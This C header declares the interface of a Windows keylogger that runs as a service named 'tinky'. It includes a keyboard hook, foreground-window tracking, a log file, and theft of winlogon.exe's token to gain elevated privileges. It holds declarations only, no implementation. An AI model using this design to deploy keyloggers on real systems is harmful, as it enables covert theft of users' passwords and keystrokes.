#ifndef TINKY_H
#define TINKY_H

#pragma warning(push, 0)
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#pragma warning(pop)

#define SERVICE_NAME "tinky"
#define WINKEY_LOG "winkey.log"
#define WINLOGON_EXE "winlogon.exe"
#define WINKEY_EXE "winkey.exe"
#define MAX_LOG_TIME 64
#define MAX_LOG_TITLE 256
#define MAX_LOG_CHARS 5

typedef struct s_command_entry {
	const char *cmd;
	BOOL (*handler)(void);
} t_command_entry;

typedef struct s_service_handles {
	SC_HANDLE scm;
	SC_HANDLE service;
} t_service_handles;

extern SERVICE_STATUS g_service_status;
extern SERVICE_STATUS_HANDLE g_service_handle;
extern HANDLE g_stop_event;
extern HHOOK g_keyboard_hook;
extern HWND g_last_foreground_window;
extern char g_log_path[MAX_PATH];

BOOL install_service(void);
BOOL start_service(void);
BOOL stop_service(void);
BOOL delete_service(void);

t_service_handles *scm_connect(DWORD access);
void scm_disconnect(t_service_handles *handles);
BOOL scm_open_service(t_service_handles *handles, DWORD access, SC_HANDLE *service);

void WINAPI service_main(DWORD argc, LPSTR *argv);
void WINAPI service_ctrl_handler(DWORD ctrl_code);

BOOL launch_keylogger(void);
void kill_keylogger(void);

DWORD get_process_id(const char *name);
BOOL token_duplicate_from_process(const char *process_name, HANDLE *token);

LRESULT CALLBACK keyboard_hook_proc(int code, WPARAM wparam, LPARAM lparam);

#endif
